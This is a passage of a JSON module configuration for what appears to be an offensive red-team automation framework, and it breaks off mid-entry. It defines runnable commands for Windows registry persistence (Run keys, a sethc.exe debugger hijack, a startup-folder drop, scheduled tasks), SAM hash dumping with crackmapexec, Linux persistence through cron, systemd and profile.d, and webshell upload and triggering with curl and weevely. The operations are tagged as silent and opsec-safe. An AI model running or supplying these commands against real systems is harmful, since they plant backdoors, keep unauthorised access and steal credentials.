          "binary": "ss",
          "args": [
            "-tlnp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Listener External Check",
          "label": "Listener External Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_listener_external_check_nmap.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "nmap",
          "args": [
            "-sT",
            "-p",
            "{port}",
            "127.0.0.1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.registry-persistence",
      "phase": "payload",
      "label": "REGISTRY PERSISTENCE",
      "summary": "Test registry-based payload execution vectors on Windows targets",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "payload",
          "type": "file",
          "required": true
        },
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "username",
          "type": "username",
          "required": true
        },
        {
          "key": "password",
          "type": "password",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Run Key Install",
          "label": "Run Key Install",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_run_key_install_nxc.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=write,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run,VALUE=TSecUpdate,DATA={payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Run Key Readback",
          "label": "Run Key Readback",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_run_key_readback_nxc.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=read,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run,VALUE=TSecUpdate"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Remote Run Key Add",
          "label": "Remote Run Key Add",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_remote_run_key_add_reg_py.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "reg.py",
          "args": [
            "{rhost}/{username}:{password}",
            "add",
            "-keyName",
            "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run",
            "-v",
            "TSecUpdate",
            "-vd",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Remote Run Key Query",
          "label": "Remote Run Key Query",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_remote_run_key_query_reg_py.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "reg.py",
          "args": [
            "{rhost}/{username}:{password}",
            "query",
            "-keyName",
            "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Image File Exec Options",
          "label": "Image File Exec Options",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_image_file_exec_options_nxc.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=write,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Image File Execution Options\\\\sethc.exe,VALUE=Debugger,DATA={payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Always Install Elevated Check",
          "label": "Always Install Elevated Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_always_install_elevated_check_nxc.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=read,KEY=HKLM\\\\SOFTWARE\\\\Policies\\\\Microsoft\\\\Windows\\\\Installer,VALUE=AlwaysInstallElevated"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "WMIC Persistence Probe",
          "label": "WMIC Persistence Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_wmic_persistence_probe_wmiexec_py.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "reg query HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "WinRM Registry Read",
          "label": "WinRM Registry Read",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_winrm_registry_read_evil_winrm.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "evil-winrm",
          "args": [
            "-i",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-e",
            "reg query HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Startup Folder Drop",
          "label": "Startup Folder Drop",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_startup_folder_drop_nxc.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "--put-file",
            "{payload}__/\\\\\\\\Windows\\\\\\\\Start Menu\\\\\\\\Programs\\\\\\\\Startup\\\\\\\\update.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Scheduled Task Create",
          "label": "Scheduled Task Create",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_scheduled_task_create_nxc.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "schtask",
            "-o",
            "ACTION=create,NAME=TSecCheck,COMMAND={payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Scheduled Task Delete",
          "label": "Scheduled Task Delete",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_scheduled_task_delete_nxc.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "schtask",
            "-o",
            "ACTION=delete,NAME=TSecCheck"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Compat Alternate",
          "label": "Compat Alternate",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_registry_persistence_compat_alternate_crackmapexec.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            }
          ],
          "runner": "script",
          "binary": "crackmapexec",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "--sam"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.linux-persistence",
      "phase": "payload",
      "label": "LINUX PERSISTENCE",
      "summary": "Test Linux persistence vectors: cron, systemd, profile and SSH",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "payload",
          "type": "file",
          "required": true
        },
        {
          "key": "name",
          "type": "text",
          "required": false,
          "default": "tsupdate"
        }
      ],
      "operations": [
        {
          "name": "Unit Enable",
          "label": "Unit Enable",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_unit_enable_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "enable",
            "{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Unit Start",
          "label": "Unit Start",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_unit_start_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "start",
            "{name}.service"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Unit Status",
          "label": "Unit Status",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_unit_status_systemctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemctl",
          "args": [
            "status",
            "{name}.service",
            "--no-pager"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Install",
          "label": "Cron Install",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_cron_install_crontab.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "crontab",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Verify",
          "label": "Cron Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_cron_verify_crontab.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "crontab",
          "args": [
            "-l"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Transient Service",
          "label": "Transient Service",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_transient_service_systemd_run.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "systemd-run",
          "args": [
            "--unit",
            "{name}",
            "--on-calendar=daily",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "One Shot Job",
          "label": "One Shot Job",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_one_shot_job_at.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "at",
          "args": [
            "now",
            "+",
            "5",
            "minutes",
            "-f",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Payload Executable",
          "label": "Payload Executable",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_payload_executable_chmod.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "chmod",
          "args": [
            "+x",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Profile Drop",
          "label": "Profile Drop",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_profile_drop_cp.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "cp",
          "args": [
            "{payload}",
            "/etc/profile.d/{name}.sh"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Cron Dir Inventory",
          "label": "Cron Dir Inventory",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_cron_dir_inventory_ls.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "-la",
            "/etc/cron.d/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Service Health Check",
          "label": "Service Health Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_service_health_check_journalctl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "journalctl",
          "args": [
            "-u",
            "{name}.service",
            "--no-pager",
            "-n",
            "20"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Process Verify",
          "label": "Process Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_linux_persistence_process_verify_ps.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "name",
              "type": "text",
              "required": false,
              "default": "",
              "help": "name"
            }
          ],
          "runner": "script",
          "binary": "ps",
          "args": [
            "aux"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.webshell-deployment",
      "phase": "payload",
      "label": "WEBSHELL DEPLOYMENT",
      "summary": "Deploy and exercise webshells on reachable web roots",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "url",
          "type": "url",
          "required": true
        },
        {
          "key": "path",
          "type": "file",
          "required": false,
          "default": "{artifacts}/shell.php"
        }
      ],
      "operations": [
        {
          "name": "PHP Shell Upload",
          "label": "PHP Shell Upload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_php_shell_upload_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-F",
            "file=@{path}",
            "{url}/upload.php"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Trigger",
          "label": "Shell Trigger",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_shell_trigger_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "{url}/uploads/shell.php?cmd=id"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "ASPX Shell Trigger",
          "label": "ASPX Shell Trigger",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_aspx_shell_trigger_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "{url}/uploads/shell.aspx?cmd=id"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "PHP Shell Generate",
          "label": "PHP Shell Generate",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_php_shell_generate_weevely.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "weevely",
          "args": [
            "generate",
            "tsecpass",
            "weevely_shell.php"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "PHP Shell Session",
          "label": "PHP Shell Session",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_php_shell_session_weevely.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "weevely",
          "args": [
            "{url}/uploads/weevely_shell.php",
            "tsecpass"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "JSP Shell Trigger",
          "label": "JSP Shell Trigger",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_jsp_shell_trigger_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "{url}/uploads/shell.jsp?cmd=id"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Upload Path Discovery",
          "label": "Upload Path Discovery",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_upload_path_discovery_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "{url}/uploads/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Persistence Verify",
          "label": "Shell Persistence Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_shell_persistence_verify_curl.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code}",
            "{url}/uploads/shell.php"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Webshell Templates",
          "label": "Webshell Templates",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_webshell_templates_nuclei.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
